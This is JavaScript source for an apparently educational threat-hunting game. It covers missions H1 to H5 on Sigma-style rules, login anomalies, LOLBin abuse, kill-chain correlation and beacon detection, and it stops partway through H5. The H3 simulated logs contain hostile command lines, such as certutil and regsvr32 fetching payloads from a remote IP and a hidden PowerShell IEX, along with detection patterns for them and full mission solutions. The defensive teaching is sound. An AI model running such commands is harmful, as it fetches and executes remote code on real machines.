/* Chapter 7: Threat hunting. Find intruders no alarm caught. H1 to H8. All simulated. */
(function () {
  const S = (v, n, what) => Eng.need(v, 'string', n, what || 'text in quotes');

  mission({
    id: 'H1', name: 'Write a rule', ch: 6, lvl: 6, pay: 760, client: 'Larkspur University',
    story: 'The university\'s security team drowns in alerts and misses the real ones. Your first job here is to write a detection the way professionals do: as a small, shareable rule, not a wall of code.',
    learn: [
      { h: 'Detection as data', p: 'A good detection is a short description of what bad looks like, kept separate from the engine that runs it. The open standard for this is a **Sigma** rule: a few lines of conditions a team can read, share and tune.' },
      { h: 'Fields and matches', p: 'A log line is a dict: `image`, `command`, `user` and so on. A rule names a field and what to look for. The match types you need: **equals**, **contains**, **startswith**, **endswith**.', code: 'line = {"image": "powershell.exe", "command": "... -enc ..."}\nprint(line["image"].endswith("powershell.exe"))\nprint("-enc" in line["command"])' },
      { h: 'Case does not matter', p: 'Attackers mix capitals to dodge clumsy rules: `PowerShell.EXE`, `-EncodedCommand`. Sigma matches text without caring about case. Lower everything on both sides and the trick stops working.', pre: 'value = "PowerShell.exe"\nwant = "powershell.EXE"', code: 'if value.lower() == want.lower():\n    print("match")' },
      { h: 'All of these, any of these', p: 'A rule block where **every** condition must hold is an AND. A field that lists several values where **any** one counts is an OR. You will build both.' },
      { h: 'Build the check', p: 'Write one function per match type, then one that reads a small rule and says yes or no. Small pieces you can test beat one big tangle.', code: 'def test(kind, value, want):\n    if kind == "contains":\n        return want.lower() in value.lower()\n    return value.lower() == want.lower()\n\nprint(test("contains", "powershell -NoP -W Hidden -Enc SQBFAFgA", "-enc"))\nprint(test("equals", "powershell -NoP -W Hidden -Enc SQBFAFgA", "-enc"))' }
    ],
    task: 'Write `matches(line, rule)`. A rule is a list of conditions; **all** must hold (AND). Each condition is `[field, kind, want]` where `kind` is `"equals"`, `"contains"`, `"startswith"` or `"endswith"`, and `want` is a **list** of one or more values; the condition matches if any value in it matches. Match without regard to case. A missing field never matches. Then `alert()` the id of every line in `logs` that matches `rule`.',
    vars: [['logs', 'process-start lines, each a dict'], ['rule', 'the detection to apply']],
    tools: { alert: { sig: 'alert(id)', doc: 'Raises an alert on one log line.', fn: (w, id) => { Eng.need(id, 'number', 'alert', 'a line id'); const r = w.d.rows.find(q => q.id === id); if (!r) return null; w.go(id); w.d.hit[id] = 1; if (r.bad) { w.badge(id, 'bad'); w.say(id, 'MATCH', 'coral'); } else { w.badge(id, 'no'); w.lose(`Line ${id} does not match the rule, but you alerted on it. ${r.why || ''}`); } return null; } } },
    setup: w => {
      const want = ['powershell.exe', 'pwsh.exe'], enc = w.pick(['-enc', '-EncodedCommand', '-ec']); w.d.rule = [['image', 'endswith', want], ['command', 'contains', ['-enc', '-encodedcommand']]];
      const mk = (image, command, bad, why) => ({ image, command, bad, why }); const R = [
        mk('C:\\\\Windows\\\\System32\\\\powershell.exe', 'powershell -enc ZQBj', 1), mk('C:\\\\tools\\\\PWSH.EXE', 'pwsh -EncodedCommand ZXhm', 1), mk('powershell.exe', '-ENC aQBleA==', 1),
        mk('C:\\\\Windows\\\\System32\\\\powershell.exe', 'powershell Get-Process', 0, 'No encoded-command flag.'), mk('C:\\\\Windows\\\\cmd.exe', 'cmd /c dir -enc', 0, 'cmd.exe does not end with powershell.exe.'), mk('C:\\\\app\\\\notpowershell.exe.log', 'open -enc', 0, 'The image ends in .log, not powershell.exe.'),
        mk('C:\\\\Program Files\\\\PowerShell\\\\pwsh.exe', 'pwsh -File build.ps1', 0, 'No encoded-command flag.'), mk('powershell.exe', '-EncodedCommand VABo', 1)];
      w.d.rows = w.shuffle(R).map((r, i) => Object.assign(r, { id: i })); w.d.hit = {}; w.vars = { logs: w.d.rows.map(r => ({ id: r.id, image: r.image, command: r.command })), rule: w.d.rule };
      w.grid(w.d.rows.map(r => ({ id: r.id, sprite: r.image.toLowerCase().includes('powershell') || r.image.toLowerCase().includes('pwsh') ? 'log' : 'file', label: '#' + r.id, info: { image: r.image, command: r.command.slice(0, 40) } })), 4);
    },
    starter: 'def test(kind, value, want):\n    value = value.lower()\n    # want is a list; return True if any value matches, for this kind\n    return False\n\ndef matches(line, rule):\n    return False\n\nfor row in logs:\n    print(row["image"])\n',
    hints: ['Loop the values: for one in want. Return True as soon as one of them matches this kind.', 'The kinds: "equals" uses ==, "contains" uses in, "startswith"/"endswith" use the string methods. Lower both sides.', 'In matches, loop the conditions. If the field is missing from the line, return False at once.', 'All conditions must pass, so return False on the first miss and True only at the end.'],
    solution: 'def test(kind, value, want):\n    value = value.lower()\n    for one in want:\n        one = one.lower()\n        if kind == "equals" and value == one:\n            return True\n        if kind == "contains" and one in value:\n            return True\n        if kind == "startswith" and value.startswith(one):\n            return True\n        if kind == "endswith" and value.endswith(one):\n            return True\n    return False\n\ndef matches(line, rule):\n    for field, kind, want in rule:\n        if field not in line:\n            return False\n        if not test(kind, line[field], want):\n            return False\n    return True\n\nfor row in logs:\n    if matches(row, rule):\n        alert(row["id"])',
    goals: w => [['Alert on every matching line', w.d.rows.every(r => !r.bad || w.d.hit[r.id])], ['Alert on nothing else', Object.keys(w.d.hit).length > 0 && w.d.rows.every(r => r.bad || !w.d.hit[r.id])]],
    win: 'Four encoded-command launches, caught by six readable lines. A rule the whole team can check beats a script only you understand.',
    real: { cmd: 'sigma convert -t splunk powershell_enc.yml', p: 'Real Sigma rules are written once in YAML and converted to Splunk, Elastic, Sentinel and more. The community shares thousands of them. You just built a tiny engine that runs one.', flip: 'Rules are guessable too. An attacker who knows yours will avoid `-enc`. Pair exact rules with broader anomaly hunting, which is the rest of this chapter.', ref: 'SigmaHQ specification; MITRE ATT&CK T1059.001 PowerShell' },
    quiz: [
      { q: 'Why match text without regard to case?', a: ['It is faster', 'Attackers vary capitals to dodge exact rules', 'Logs are always lower case'], c: 1, why: 'PowerShell.EXE and powershell.exe are the same program; a case-sensitive rule misses one.' },
      { q: 'A rule block lists two fields that must both hold. That is:', a: ['An OR', 'An AND', 'A NOT'], c: 1, why: 'Every condition in the block must be true. A list of values inside one field is the OR.' }]
  });

  mission({
    id: 'H2', name: 'Rare is interesting', ch: 6, lvl: 6, pay: 780, client: 'Tidewater Ferries',
    story: 'No single login here looks wrong. That is the problem. The intruder is doing ordinary things, just from the wrong place and at the wrong time. You hunt by what is rare, not by what is banned.',
    learn: [
      { h: 'Baselines, not blocklists', p: 'You cannot list every bad login. Instead you learn what **normal** looks like for each account, then flag the departures. This is **anomaly detection**, and it catches attacks nobody has a rule for yet.' },
      { h: 'Count what usually happens', p: 'Go over history and tally, per user, which countries and which hours they normally appear from. A dict of dicts holds it tidily.', code: 'seen = {}\nfor e in history:\n    seen.setdefault(e["user"], {})\n    c = seen[e["user"]]\n    c[e["country"]] = c.get(e["country"], 0) + 1' },
      { h: 'New is a signal', p: 'A country this user has never signed in from is worth a look. So is an hour far outside their usual range. Neither is proof; both are leads.' },
      { h: 'Impossible travel', p: 'Two logins from far-apart countries minutes apart means one of them is not really them. You will spot a session that jumps continents inside an hour.' },
      { h: 'Score, then rank', p: 'Give a point for each unusual thing and sort by the total. Analysts cannot chase everything, so the highest scores go to the top of the queue.' }
    ],
    task: 'Learn each user\'s normal countries from `history`. Then for each login in `today`, add points:\n+2 if the `"country"` is one this user has **never** used before.\n+1 if the `"hour"` is before `quiet_start` or after `quiet_end` (the quiet night hours).\n+3 if this user has **another** login in `today` from a **different** country within `gap` hours (impossible travel), counted for both.\n`flag()` every login that scores `threshold` or more.',
    vars: [['history', 'past logins: "user", "country", "hour"'], ['today', 'today\'s logins: "id", "user", "country", "hour"'], ['quiet_start', 'end of the night, e.g. 7'], ['quiet_end', 'start of the night, e.g. 22'], ['gap', 'hours that make travel impossible'], ['threshold', 'score that earns a flag']],
    tools: { flag: { sig: 'flag(id)', doc: 'Sends one login for review.', fn: (w, id) => { Eng.need(id, 'number', 'flag', 'a login id'); const r = w.d.rows.find(q => q.id === id); if (!r) return null; w.go(id); w.d.hit[id] = 1; w.badge(id, r.bad ? 'bad' : 'warn'); w.say(id, 'SCORE ' + r.score, r.bad ? 'coral' : 'yellow'); return null; } } },
    setup: w => {
      const home = w.pick(['GB', 'IE', 'FR', 'NL']), users = ['aki', 'ben', 'cat', 'dom', 'eve'], qs = 7, qe = 22, gap = 2, thr = 3; const H = []; users.forEach(u => { for (let i = 0; i < 20; i++) H.push({ user: u, country: w.rnd() < 0.85 ? home : w.pick(['GB', 'IE', 'FR', 'NL', 'DE']), hour: w.int(8, 20) }); });
      const normal = {}; users.forEach(u => { normal[u] = new Set(H.filter(e => e.user === u).map(e => e.country)); });
      const T = []; let id = 0; const add = (user, country, hour) => T.push({ id: id++, user, country, hour }); users.forEach(u => add(u, home, w.int(9, 17)));
      add('ben', 'RU', 3); /* new country + night */ const t = w.int(9, 15); add('cat', home, t); add('cat', 'BR', t + 1); /* impossible travel */ add('dom', home, w.int(10, 16)); add('dom', home, w.int(10, 16));
      w.d.rows = w.shuffle(T); w.vars = { history: w.shuffle(H), today: w.d.rows.map(r => ({ id: r.id, user: r.user, country: r.country, hour: r.hour })), quiet_start: qs, quiet_end: qe, gap, threshold: thr };
      /* compute the true score the same way the solution does */
      w.d.rows.forEach(r => { let s = 0; if (!normal[r.user].has(r.country)) s += 2; if (r.hour < qs || r.hour > qe) s += 1; w.vars.today.forEach(o => { if (o.id !== r.id && o.user === r.user && o.country !== r.country && Math.abs(o.hour - r.hour) <= gap) s += 3; }); r.score = s; r.bad = s >= thr; });
      w.grid(w.d.rows.map(r => ({ id: r.id, sprite: 'user', label: r.user, info: { user: r.user, country: r.country, hour: r.hour + ':00' } })), 4, { hub: 1 }); w.hub({ sprite: 'globe', info: { device: 'Login gateway', home_country: home } }); w.d.hit = {};
    },
    starter: 'seen = {}\nfor e in history:\n    seen.setdefault(e["user"], set()).add(e["country"])\n\nfor login in today:\n    score = 0\n    # add points, then flag if score >= threshold\n    print(login["user"], login["country"], login["hour"])\n',
    hints: ['New country: if login["country"] not in seen[login["user"]]: score += 2', 'Night: if login["hour"] < quiet_start or login["hour"] > quiet_end: score += 1', 'Impossible travel: loop other in today, same user, different country, abs(hour difference) <= gap, then score += 3.', 'After scoring, if score >= threshold: flag(login["id"]).'],
    solution: 'seen = {}\nfor e in history:\n    seen.setdefault(e["user"], set()).add(e["country"])\n\nfor login in today:\n    score = 0\n    if login["country"] not in seen.get(login["user"], set()):\n        score += 2\n    if login["hour"] < quiet_start or login["hour"] > quiet_end:\n        score += 1\n    for other in today:\n        if other["id"] != login["id"] and other["user"] == login["user"]:\n            if other["country"] != login["country"] and abs(other["hour"] - login["hour"]) <= gap:\n                score += 3\n    if score >= threshold:\n        flag(login["id"])',
    goals: w => [['Flag every suspicious login', w.d.rows.every(r => !r.bad || w.d.hit[r.id])], ['Flag nothing ordinary', Object.keys(w.d.hit).length > 0 && w.d.rows.every(r => r.bad || !w.d.hit[r.id])]],
    win: 'Two accounts stood out: one signing in from a new country at 3am, one that was in two continents within the hour. No rule named them. The baseline did.',
    real: { cmd: 'login events | stats by user, country | where country not in usual', p: 'This is the heart of UEBA, user and entity behaviour analytics, built into tools like Microsoft Sentinel. The idea is older and simpler than the marketing: learn normal, flag the rest.', flip: 'Baselines drift. A real move abroad looks like an attack for a day. Tune the scores and let analysts mark false alarms, or people stop trusting the queue.', ref: 'MITRE ATT&CK T1078 Valid Accounts; the "impossible travel" detection pattern' },
    quiz: [
      { q: 'Why hunt by rarity instead of a blocklist?', a: ['Blocklists are slow', 'It catches attacks you have no rule for yet', 'Rarity never gives false alarms'], c: 1, why: 'Learning normal flags the new and strange, including techniques nobody has named.' },
      { q: 'What makes "impossible travel" suspicious?', a: ['Travel is banned', 'One account appears too far apart, too fast, to be one person', 'Foreign logins are always bad'], c: 1, why: 'Two distant countries minutes apart means at least one session is not really them.' }]
  });

  mission({
    id: 'H3', name: 'Living off the land', ch: 6, lvl: 7, pay: 820, client: 'Redgate Hospital',
    story: 'The hospital\'s antivirus is quiet, yet something moved through the network last night. The intruder brought no malware. They used the tools already on every Windows machine, bent to the wrong purpose.',
    learn: [
      { h: 'Nothing to scan for', p: 'Modern attackers **live off the land**: they use trusted, signed, built-in programs, so there is no virus file to find. The signal is not the program but the way it is used.' },
      { h: 'Trusted tools, wrong jobs', p: '`certutil` verifies certificates, and also downloads files. `regsvr32` registers components, and also runs code from a URL. `rundll32`, `mshta`, `bitsadmin`: all normal, all abusable. These are the **LOLBins** (living-off-the-land binaries).' },
      { h: 'The giveaway is the arguments', p: '`certutil` is fine. `certutil -urlcache -f http://... x.exe` is a download. You match the tool **and** the tell-tale argument together, so ordinary use stays quiet.', pre: 'tool = "certutil.exe"\nargs = "-urlcache -split -f http://files.test/a.exe a.exe"', code: 'if tool == "certutil.exe" and "-urlcache" in args and "http" in args:\n    print("suspicious")' },
      { h: 'Parent and child', p: 'Context sharpens it. `winword.exe` launching `powershell.exe` is a document running code: a classic opening move. A rule can check what **started** the process, not just the process.' },
      { h: 'Rules with exceptions', p: 'A patch tool may use the same commands for real. You match the pattern, then exempt a known-good parent path. That keeps the noise down without opening the hole.' }
    ],
    task: 'Go through `events`. Each has `"process"`, `"parent"` and `"args"`. `flag()` the id when any pattern holds, unless the `"parent"` is in `trusted_parents`:\n1. `certutil.exe` with `-urlcache` **and** `http` in args.\n2. `regsvr32.exe` with `scrobj.dll` **and** `http` in args.\n3. An office app (`winword.exe`, `excel.exe`) that is the parent of `powershell.exe` or `cmd.exe`.\nMatch tool names case-insensitively, by the end of the path.',
    vars: [['events', 'process-start events'], ['trusted_parents', 'patch-tool paths that are allowed to do this']],
    tools: { flag: { sig: 'flag(id)', doc: 'Flags one event as living-off-the-land abuse.', fn: (w, id) => { Eng.need(id, 'number', 'flag', 'an event id'); const r = w.d.rows.find(q => q.id === id); if (!r) return null; w.go(id); w.d.hit[id] = 1; w.badge(id, r.bad ? 'bad' : 'no'); w.say(id, r.bad ? 'ABUSE' : 'FALSE', r.bad ? 'coral' : 'steel'); if (!r.bad) w.lose(`Event ${id} is not abuse. ${r.why || ''}`); return null; } } },
    setup: w => {
      const trusted = ['C:\\\\Program Files\\\\PatchGuard\\\\pg.exe']; const E = [
        ['C:\\\\Windows\\\\System32\\\\certutil.exe', 'explorer.exe', '-urlcache -f http://198.51.100.9/x.exe x.exe', 1],
        ['C:\\\\Windows\\\\System32\\\\certutil.exe', 'cmd.exe', '-hashfile report.pdf SHA256', 0, 'certutil checking a hash, no download.'],
        ['C:\\\\Windows\\\\System32\\\\REGSVR32.EXE', 'explorer.exe', '/s /n /u /i:http://198.51.100.9/a.sct scrobj.dll', 1],
        ['C:\\\\Windows\\\\System32\\\\regsvr32.exe', 'installer.exe', '/s goodlib.dll', 0, 'regsvr32 registering a local library.'],
        ['C:\\\\Program Files\\\\Microsoft Office\\\\WINWORD.EXE', 'explorer.exe', 'invoice.docx', 0, 'Word opening a document, with no child process.'],
        ['C:\\\\Windows\\\\System32\\\\powershell.exe', 'C:\\\\Program Files\\\\Microsoft Office\\\\excel.exe', '-w hidden -c IEX', 1],
        ['C:\\\\Windows\\\\System32\\\\cmd.exe', 'C:\\\\Program Files\\\\Microsoft Office\\\\winword.exe', '/c whoami', 1],
        ['C:\\\\Windows\\\\System32\\\\certutil.exe', 'C:\\\\Program Files\\\\PatchGuard\\\\pg.exe', '-urlcache -f http://patch.internal/u.exe u.exe', 0, 'Same commands, but the trusted patch tool started it.'],
        ['C:\\\\Windows\\\\System32\\\\powershell.exe', 'explorer.exe', '-c Get-Date', 0, 'PowerShell from the desktop, benign, not from Office.']];
      w.d.rows = w.shuffle(E).map(([process, parent, args, bad, why], i) => ({ id: i, process, parent, args, bad, why })); w.d.hit = {}; w.vars = { events: w.d.rows.map(r => ({ id: r.id, process: r.process, parent: r.parent, args: r.args })), trusted_parents: trusted };
      w.grid(w.d.rows.map(r => ({ id: r.id, sprite: r.bad ? 'bug' : 'log', label: '#' + r.id, info: { process: r.process.split('\\\\').pop(), parent: r.parent.split('\\\\').pop(), args: r.args.slice(0, 36) } })), 3);
    },
    starter: 'def ends(path, name):\n    return path.lower().endswith(name)\n\nfor e in events:\n    if e["parent"] in trusted_parents:\n        continue\n    # the three patterns\n    print(ends(e["process"], "certutil.exe"), e["args"])\n',
    hints: ['Pattern 1: ends(process, "certutil.exe") and "-urlcache" in args and "http" in args.', 'Pattern 2: ends(process, "regsvr32.exe") and "scrobj.dll" in args.lower() and "http" in args.', 'Pattern 3: process ends with powershell.exe or cmd.exe, and the parent ends with winword.exe or excel.exe.', 'Skip trusted parents with continue before you test the patterns.'],
    solution: 'def ends(path, name):\n    return path.lower().endswith(name)\n\nfor e in events:\n    if e["parent"] in trusted_parents:\n        continue\n    p = e["process"]\n    args = e["args"].lower()\n    bad = False\n    if ends(p, "certutil.exe") and "-urlcache" in args and "http" in args:\n        bad = True\n    if ends(p, "regsvr32.exe") and "scrobj.dll" in args and "http" in args:\n        bad = True\n    if (ends(p, "powershell.exe") or ends(p, "cmd.exe")) and (ends(e["parent"], "winword.exe") or ends(e["parent"], "excel.exe")):\n        bad = True\n    if bad:\n        flag(e["id"])',
    goals: w => [['Flag every abuse', w.d.rows.every(r => !r.bad || w.d.hit[r.id])], ['No false flags', Object.keys(w.d.hit).length > 0 && w.d.rows.every(r => r.bad || !w.d.hit[r.id])]],
    win: 'Four trusted tools, all turned against the hospital, and one patch job that only looked the same. The antivirus never had a file to find; you found the behaviour.',
    real: { cmd: 'Sysmon Event ID 1 (process create) + a LOLBAS watchlist', p: 'Defenders keep a public list of these binaries (LOLBAS) and watch for the known abusive arguments and parent-child pairs, exactly as you did.', flip: 'Allow-listing which programs may run at all is stronger than chasing arguments, but it is hard to deploy. Most teams do both: a short allow list plus behaviour rules.', ref: 'MITRE ATT&CK T1218 System Binary Proxy Execution, T1105 Ingress Tool Transfer; the LOLBAS project' },
    quiz: [
      { q: 'Why does antivirus often miss living-off-the-land attacks?', a: ['It is turned off', 'There is no malicious file, just trusted tools misused', 'The tools are encrypted'], c: 1, why: 'The programs are signed and legitimate. The abuse is in how they are used.' },
      { q: 'What usually separates abuse from ordinary use of these tools?', a: ['The time of day', 'The specific arguments and the parent process', 'The file size'], c: 1, why: 'certutil is fine until -urlcache fetches a URL; Word is fine until it spawns PowerShell.' }]
  });

  mission({
    id: 'H4', name: 'Follow the kill chain', ch: 6, lvl: 7, pay: 840, client: 'Aldergrove Council',
    story: 'The council has thousands of alerts and no story. One real intrusion is buried in the noise, scattered across machines and hours. You will stitch the scattered events into a single attack, in order.',
    learn: [
      { h: 'Attacks have a shape', p: 'A real intrusion moves through stages: get in, run code, stay in, look around, grab data, send it out. Frameworks like the **kill chain** and **MITRE ATT&CK** name these stages so teams share a language.' },
      { h: 'One event means little', p: 'A failed login, a new scheduled task, a big upload: each is common alone. The **sequence**, on one trail, in a sensible order, is the intrusion.' },
      { h: 'Follow the thread', p: 'Pick a key that ties events together, here the `host`, and gather each host\'s events in time order. A dict of lists does it.', code: 'by_host = {}\nfor e in sorted(events, key=lambda x: x["time"]):\n    by_host.setdefault(e["host"], []).append(e)' },
      { h: 'Order matters', p: 'Give each stage a rank: access 1, execution 2, persistence 3, discovery 4, collection 5, exfiltration 6. A host whose events climb through several stages, ending in data leaving, is your intrusion.' },
      { h: 'Report the chain', p: 'When a host shows a run of stages that reaches exfiltration, hand the ordered list of stages to `report_chain()`. That is what an analyst escalates: not an alert, a story.' }
    ],
    task: 'Group `events` by `"host"`, each host\'s events sorted by `"time"`. Map each `"stage"` to a rank with `stage_rank`. A host is compromised when its events, in time order, reach at least `min_stages` **different** stages ending in `"exfiltration"`. For the one such host, `report_chain()` with the list of its stage names in time order (keep repeats out: each new stage once, in the order it first appears).',
    vars: [['events', 'alerts: "host", "time", "stage"'], ['stage_rank', 'the order number for each stage'], ['min_stages', 'how many stages make a real chain']],
    tools: { report_chain: { sig: 'report_chain(stages)', doc: 'Escalates one ordered chain of stages.', fn: (w, stages) => { if (!Array.isArray(stages)) throw new Py.PyErr('TypeError', 'report_chain() needs a list of stage names'); w.d.reported = stages.map(String); w.go(w.d.badHost); w.say(w.d.badHost, 'CHAIN', 'coral'); w.zap(w.d.badHost, 'coral'); w.badge(w.d.badHost, 'bad'); return null; } } },
    setup: w => {
      const rank = { access: 1, execution: 2, persistence: 3, discovery: 4, collection: 5, exfiltration: 6 }, hosts = ['pc-12', 'pc-37', 'pc-41', 'srv-3', 'pc-58'], min = 4; w.d.badHost = w.pick(hosts); const E = []; let t = 100;
      const chain = ['access', 'execution', 'persistence', 'discovery', 'collection', 'exfiltration'], tm = {}; chain.forEach(stage => { E.push({ host: w.d.badHost, time: t, stage }); tm[stage] = t; t += w.int(3, 30); });
      E.push({ host: w.d.badHost, time: tm.discovery + 1, stage: 'discovery' }); /* a repeat, just after the first, so dedup keeps the order */
      hosts.filter(h => h !== w.d.badHost).forEach(h => { const k = w.int(1, 3), picks = w.sample(['access', 'execution', 'discovery', 'persistence', 'collection'], k); picks.forEach(stage => E.push({ host: h, time: w.int(90, 200), stage })); });
      w.d.want = chain.slice(); w.vars = { events: w.shuffle(E), stage_rank: rank, min_stages: min };
      w.grid(hosts.map(h => ({ id: h, sprite: h.startsWith('srv') ? 'server' : 'pc', label: h, info: { host: h, alerts: E.filter(e => e.host === h).length } })), 5, { hub: 1 }); w.hub({ sprite: 'log', info: { device: 'Council SIEM' } });
    },
    after: function* (w) { if (!w.d.reported) { w.lose('No chain was reported. Build the ordered stage list for the compromised host and pass it to report_chain().'); return; } const got = w.d.reported, want = w.d.want; if (got.length !== want.length || got.some((s, i) => s !== want[i])) { w.lose(`The chain you reported was ${JSON.stringify(got)}. The host's real path, in order with no repeats, is ${JSON.stringify(want)}.`); return; } w.d.ok = 1; },
    starter: 'by_host = {}\nfor e in sorted(events, key=lambda x: x["time"]):\n    by_host.setdefault(e["host"], []).append(e)\n\nfor host in by_host:\n    stages = []\n    for e in by_host[host]:\n        if e["stage"] not in stages:\n            stages.append(e["stage"])\n    print(host, stages)\n',
    hints: ['You already build each host\'s stage list in order with no repeats. Keep that.', 'A host qualifies when len(stages) >= min_stages and stages[-1] == "exfiltration".', 'When a host qualifies, call report_chain(stages) with that list.', 'Only one host ends in exfiltration with enough stages; the sort by time keeps the order right.'],
    solution: 'by_host = {}\nfor e in sorted(events, key=lambda x: x["time"]):\n    by_host.setdefault(e["host"], []).append(e)\n\nfor host in by_host:\n    stages = []\n    for e in by_host[host]:\n        if e["stage"] not in stages:\n            stages.append(e["stage"])\n    if len(stages) >= min_stages and stages[-1] == "exfiltration":\n        report_chain(stages)',
    goals: w => [['Report the real intrusion chain, in order', w.d.ok]],
    win: 'Scattered across six hours and one machine: a login, code, a foothold, a look around, a pile of files, and the upload that sent them out. One story, escalated.',
    real: { cmd: 'events | sort time | stats values(stage) by host', p: 'This is what a SIEM and a good analyst do together: correlate events into a timeline, then map it to ATT&CK stages so the response team knows how far in the attacker got.', flip: 'Attackers break the chain on purpose: long waits, different machines, borrowed accounts. Correlation that only looks at a short window or one host misses them.', ref: 'Lockheed Martin Cyber Kill Chain; MITRE ATT&CK tactics (TA0001 to TA0011)' },
    quiz: [
      { q: 'Why look at a sequence instead of single alerts?', a: ['Single alerts are always false', 'The ordered sequence is what reveals a real intrusion', 'Sequences are faster to read'], c: 1, why: 'Each event is common alone; the chain through several stages is the attack.' },
      { q: 'Which stage ending a chain is the clearest sign data was stolen?', a: ['Discovery', 'Exfiltration', 'Execution'], c: 1, why: 'Exfiltration is data leaving. Reaching it means the earlier stages succeeded.' }]
  });

  mission({
    id: 'H5', name: 'Signal in the noise', ch: 6, lvl: 7, pay: 860, client: 'Silverline Post',
    story: 'A beacon hides here by being boring. Its timing is almost regular but jittered, and it is drowned in normal web traffic. You sharpen the beacon-hunt from contract Y with a measure of how machine-like the rhythm is.',
    learn: [
      { h: 'Machines keep time', p: 'Malware that phones home does so on a schedule. People do not. A connection whose gaps are suspiciously even is a lead, even when the attacker adds random **jitter** to blur it.' },
      { h: 'Measure the spread', p: 'Collect the gaps between connections. If they cluster tightly around one value, the source is probably a machine. The **average** gap is the centre; the spread tells you how tight.', pre: 'times = [0, 60, 121, 180]', code: 'gaps = [times[i] - times[i-1] for i in range(1, len(times))]\navg = sum(gaps) / len(gaps)\nprint(gaps, avg)' },
      { h: 'Coefficient of variation', p: 'A fair measure of "how tight" is the spread divided by the average. Small means regular. The game gives you `stdev(list)`, so you compute `stdev(gaps) / avg`. A human\'s browsing scores high; a beacon scores low.', pre: 'gaps = [60, 61, 59]\navg = 60', code: 'cv = stdev(gaps) / avg\nprint(cv)' },
      { h: 'Volume rules out the chatty', p: 'A source with only three connections can look regular by luck. Require a minimum number of connections before you trust the measure.' },
      { h: 'Two tests together', p: 'Low coefficient of variation **and** enough connections **and** a destination you do not already trust. All three, or you drown analysts in false alarms.' }
    ],
    task: 'For each source in `flows` (`"host"`, `"dest"`, `"times"` in seconds):\n1. Need at least `min_hits` connection times.\n2. Compute the gaps, their average, and `cv = stdev(gaps) / avg`.\n3. If `cv <= max_cv` and the `"dest"` is not in `known_good`, it is a beacon: `quarantine()` the host and `block()` the dest.',
    vars: [['flows', 'per source: "host", "dest", "times"'], ['known_good', 'destinations already trusted'], ['min_hits', 'fewest connections to judge'], ['max_cv', 'the highest regularity score that still counts as a beacon']],
    tools: {
      stdev: { sig: 'stdev(numbers)', doc: 'The standard deviation (spread) of a list of numbers.', fn: (w, a) => { if (!Array.isArray(a) || !a.length) throw new Py.PyErr('ValueError', 'stdev() needs a non-empty list'); const n = a.length, m = a.reduce((x, y) => x + Number(y), 0) / n, v = a.reduce((x, y) => x + (Number(y) - m) ** 2, 0) / n; return Math.sqrt(v); } },
      quarantine: { sig: 'quarantine(host)', doc: 'Takes a machine off the network.', fn: (w, h) => { S(h, 'quarantine', 'a host'); const r = w.d.rows.find(q => q.host === h); if (!r) return null; w.go(h); w.d.q[h] = 1; w.badge(h, r.bad ? 'bad' : 'no'); if (!r.bad) w.lose(`${h} is not a beacon. ${r.why || ''}`); return null; } },
      block: { sig: 'block(dest)', doc: 'Blocks a destination.', fn: (w, d) => { S(d, 'block', 'a destination'); w.d.b[d] = 1; return null; } }
    },
    setup: w => {
      const minH = 6, maxcv = 0.15, good = ['updates.example', 'cdn.example'], rows = [];
      const beacon = (host, dest) => { const t = [w.int(0, 50)], base = w.int(55, 65); for (let i = 1; i < w.int(8, 12); i++) t.push(t[i - 1] + base + w.int(-4, 4)); return { host, dest, times: t, bad: 1 }; };
      const human = (host, dest, why) => { const t = [w.int(0, 50)]; for (let i = 1; i < w.int(7, 14); i++) t.push(t[i - 1] + w.int(5, 400)); return { host, dest, times: t, bad: 0, why: why || 'Its gaps are all over the place: a person browsing.' }; };
      rows.push(beacon('pc-9', '203.0.113.' + w.int(2, 200)), beacon('pc-21', 'sync.bad.example'));
      rows.push(human('pc-4', 'news.example'), human('pc-7', 'shop.example'));
      rows.push({ host: 'pc-30', dest: 'updates.example', times: [0, 60, 120, 180, 240, 300, 360], bad: 0, why: 'Perfectly regular, but updates.example is in known_good.' });
      rows.push({ host: 'pc-33', dest: 'rare.example', times: [10, 72, 140], bad: 0, why: 'Only 3 connections: too few to trust.' });
      w.d.rows = w.shuffle(rows); w.d.q = {}; w.d.b = {}; w.vars = { flows: w.d.rows.map(r => ({ host: r.host, dest: r.dest, times: r.times })), known_good: good, min_hits: minH, max_cv: maxcv };
      w.grid(w.d.rows.map(r => ({ id: r.host, sprite: r.bad ? 'bug' : 'pc', label: r.host, info: { host: r.host, dest: r.dest, connections: r.times.length } })), 3, { hub: 1 }); w.hub({ sprite: 'globe', info: { device: 'Proxy' } });
    },
    after: function* (w) {
      for (const r of w.d.rows) { if (r.bad && !(w.d.q[r.host] && w.d.b[r.dest])) { w.lose(`You missed the beacon on ${r.host} to ${r.dest}. Quarantine the host and block the dest.`); return; } }
      w.d.ok = Object.keys(w.d.q).length > 0;
    },
    starter: 'for f in flows:\n    times = sorted(f["times"])\n    if len(times) < min_hits:\n        continue\n    gaps = [times[i] - times[i - 1] for i in range(1, len(times))]\n    avg = sum(gaps) / len(gaps)\n    # cv = stdev(gaps) / avg, then the two tests\n    print(f["host"], avg)\n',
    hints: ['cv = stdev(gaps) / avg', 'A beacon has cv <= max_cv and f["dest"] not in known_good.', 'When both hold: quarantine(f["host"]) and block(f["dest"]).', 'The min_hits check with continue already drops the too-quiet sources.'],
    solution: 'for f in flows:\n    times = sorted(f["times"])\n    if len(times) < min_hits:\n        continue\n    gaps = [times[i] - times[i - 1] for i in range(1, len(times))]\n    avg = sum(gaps) / len(gaps)\n    cv = stdev(gaps) / avg\n    if cv <= max_cv and f["dest"] not in known_good:\n        quarantine(f["host"])\n        block(f["dest"])',
    goals: w => [['Catch both beacons', w.d.rows.every(r => !r.bad || (w.d.q[r.host] && w.d.b[r.dest]))], ['Leave the rest alone', w.d.ok && w.d.rows.every(r => r.bad || !w.d.q[r.host])]],
    win: 'Two machines were checking in like clockwork, jitter and all, to addresses nobody trusted. The regular rhythm gave them away.',
    real: { cmd: 'RITA / Zeek: connection interval analysis', p: 'Tools such as RITA score exactly this: how beacon-like a source is, from the regularity of its timing. The maths is the coefficient of variation you just used.', flip: 'Smart malware adds heavy jitter and random extra traffic to raise its score. Hunters add long observation windows and watch total data volume as a second signal.', ref: 'MITRE ATT&CK T1071 Application Layer Protocol, T1573 Encrypted Channel' },
    quiz: [
      { q: 'A low spread-over-average for connection gaps suggests what?', a: ['A person browsing', 'An automated, scheduled check-in', 'A broken network'], c: 1, why: 'Tight, even gaps are machine-like. People are irregular.' },
